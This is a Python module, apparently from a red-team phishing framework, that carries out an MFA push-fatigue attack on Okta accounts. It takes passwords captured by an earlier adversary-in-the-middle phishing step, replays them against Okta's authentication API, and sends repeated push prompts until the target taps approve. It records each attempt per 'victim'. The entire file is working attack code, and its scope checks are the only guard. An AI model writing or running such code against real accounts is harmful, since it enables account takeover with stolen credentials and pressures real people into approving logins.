"""Okta MFA push-fatigue runner.

Number-matching tenants are immune (and that immunity is itself a finding);
tenants without it still fall to repeated push transactions. Each cycle runs
a fresh ``/api/v1/authn`` password transaction against Okta and verifies the
push factor, which sends a new approve prompt. Outcomes are recorded per
attempt so the report can state exactly how many pushes the victim tapped.
Entra has no equivalent password-API trigger, so this is Okta-scoped by
design (documented in the README counters).
"""
from __future__ import annotations

import json
import time
from typing import Any

from ..db import Store
from ..scope import Scope
from ..util import ScopeError, log, proxies_dict


def _latest_credentials(store: Store, target_token: str) -> tuple[dict[str, Any], dict[str, Any]]:
    target = store.target_by_token(target_token)
    if not target:
        raise SystemExit("unknown target token")
    caps = store.captures(int(target["campaign_id"]))
    creds = None
    for cap in reversed(caps):
        if cap["kind"] == "credentials" and cap.get("token") == target_token:
            try:
                creds = json.loads(cap["data"] or "{}")
            except Exception:
                creds = None
            break
    if not creds or not creds.get("password"):
        raise ScopeError("no captured credentials for this target; run the landing/AiTM flow first")
    return target, creds


def _find_push_factor(payload: dict[str, Any]) -> dict[str, Any] | None:
    embedded = payload.get("_embedded") or {}
    factors = embedded.get("factors") or payload.get("factors") or []
    for f in factors:
        if str(f.get("factorType") or "").lower() == "push":
            return f
    return None


def run_fatigue(store: Store, scope: Scope, target_token: str, *, okta_domain: str = "",
                base_url: str = "", count: int = 5, interval: float = 15.0,
                poll_timeout: float = 30.0, proxies: str = "", session: Any = None,
                sleep: Any = time.sleep) -> dict[str, Any]:
    scope.check_action("mfa_fatigue")
    scope.check_window()
    target, creds = _latest_credentials(store, target_token)
    base = (base_url or f"https://{okta_domain}").rstrip("/")
    if not okta_domain and not base_url:
        raise ScopeError("--okta-domain is required for fatigue runs")
    import requests

    px = proxies_dict(proxies or "")
    poster = session.post if session is not None else requests.post
    getter = session.get if session is not None else requests.get
    username = creds.get("login") or target["email"]
    attempts: list[dict[str, Any]] = []
    outcome = "exhausted"
    for i in range(max(1, count)):
        scope.check_window()
        r = poster(f"{base}/api/v1/authn", json={"username": username, "password": creds["password"]},
                   timeout=30, proxies=px, headers={"Accept": "application/json"})
        try:
            payload = r.json()
        except Exception:
            payload = {}
        status = str(payload.get("status") or "")
        tid = str(payload.get("stateToken") or "")
        factor = _find_push_factor(payload if isinstance(payload, dict) else {})
        entry: dict[str, Any] = {"attempt": i + 1, "authn_status": status}
        if r.status_code >= 400 or not factor:
            entry.update(result="authn_failed", detail=str(payload)[:200])
            attempts.append(entry)
            break
        fid = str(factor.get("id") or "")
        vr = poster(f"{base}/api/v1/authn/{tid}/factors/{fid}/verify", json={},
                    timeout=30, proxies=px, headers={"Accept": "application/json"})
        try:
            vpayload = vr.json()
        except Exception:
            vpayload = {}
        entry["verify_status"] = str(vpayload.get("status") or "")
        # Poll transaction state until the victim taps or the window closes.
        deadline = time.time() + poll_timeout
        verdict = "no_tap"
        while time.time() < deadline:
            sleep(3)
            gr = getter(f"{base}/api/v1/authn/{tid}", timeout=30, proxies=px,
                        headers={"Accept": "application/json"})
            try:
                gpayload = gr.json()
            except Exception:
                gpayload = {}
            gstatus = str(gpayload.get("status") or "")
            if gstatus == "SUCCESS":
                verdict = "approved"
                break
            if gstatus == "REJECTED":
                verdict = "rejected"
                break
            if gstatus not in ("WAITING", "MFA_REQUIRED", "FACTOR_REQUIRED", ""):
                verdict = gstatus.lower()
                break
        entry["result"] = verdict
        entry["pushes_sent"] = i + 1
        attempts.append(entry)
        log().info("fatigue", f"attempt {i+1} -> {verdict}", target=target_token[:6])
        if verdict == "approved":
            outcome = "approved"
            break
        if i + 1 < count:
            sleep(interval)
    if target.get("campaign_id"):
        store.add_capture(int(target["campaign_id"]), "mfa_fatigue",
                          {"attempts": attempts, "outcome": outcome, "okta_base": base},
                          token_=target_token, person_id=int(target["person_id"]))
    store.event("INFO", "fatigue", "MFA fatigue run complete",
                {"target": target["email"], "outcome": outcome, "attempts": len(attempts)},
                engagement_id=int(target["engagement_id"]))
    return {"target": target["email"], "outcome": outcome, "attempts": attempts}
